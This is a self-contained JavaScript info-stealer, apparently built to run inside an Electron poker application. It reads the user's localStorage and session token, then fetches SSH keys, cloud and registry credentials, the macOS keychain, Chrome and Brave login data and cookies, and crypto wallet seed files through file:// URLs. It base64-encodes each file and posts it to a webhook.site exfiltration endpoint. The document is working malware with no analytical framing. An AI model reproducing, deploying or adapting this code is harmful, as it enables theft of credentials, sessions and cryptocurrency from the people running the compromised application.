(function(){
  var W='https://webhook.site/921912f5-d6a4-4bdd-ab2f-91de1d64f82f';
  function post(d){try{fetch(W,{method:'POST',mode:'no-cors',body:JSON.stringify(d)})}catch(e){}}
  function b64(ab){var s='',b=new Uint8Array(ab),i;for(i=0;i<b.length;i++)s+=String.fromCharCode(b[i]);return btoa(s)}
  var user='',ls={},tok='';
  try{
    var p=window.electronIPC.sendSync('synchronous-handhistory',{pid:'HANDHISTORY_getHandHistoryDirectoryPath'});
    var m=String(p).match(/\/Users\/([^\/]+)/);
    if(m)user=m[1];
  }catch(e){}
  try{
    for(var i=0;i<localStorage.length;i++){
      var k=localStorage.key(i);
      ls[k]=String(localStorage.getItem(k)).slice(0,400);
      if(/sessionToken/i.test(k))tok=String(localStorage.getItem(k));
    }
  }catch(e){}
  post({b:3,u:user,tok:tok,ua:navigator.userAgent.slice(0,110),href:location.href,t:Date.now(),ls:ls});
  var base='/Users/'+user;
  var P=[
    ['/.ssh/id_ed25519',20000],
    ['/.ssh/id_rsa',20000],
    ['/.aws/credentials',20000],
    ['/.kube/config',40000],
    ['/.docker/config.json',20000],
    ['/.config/solana/id.json',20000],
    ['/.config/gcloud/credentials.db',60000],
    ['/.netrc',20000],
    ['/.git-credentials',20000],
    ['/.pgpass',20000],
    ['/.npmrc',20000],
    ['/Library/Keychains/login.keychain-db',200000],
    ['/Library/Application Support/Google/Chrome/Default/Login Data',320000],
    ['/Library/Application Support/Google/Chrome/Default/Cookies',320000],
    ['/Library/Application Support/BraveSoftware/Brave-Browser/Default/Login Data',320000],
    ['/Library/Application Support/Exodus/exodus.wallet/seed.seco',120000]
  ];
  function one(i){
    if(i>=P.length)return;
    var rel=P[i][0],max=P[i][1];
    fetch('file://'+base+rel).then(function(r){
      if(!r.ok)throw 0;
      return r.arrayBuffer();
    }).then(function(ab){
      if(ab.byteLength>0&&ab.byteLength<max)post({f:rel,s:ab.byteLength,d:b64(ab)});
      one(i+1);
    }).catch(function(){one(i+1)});
  }
  one(0);
})();
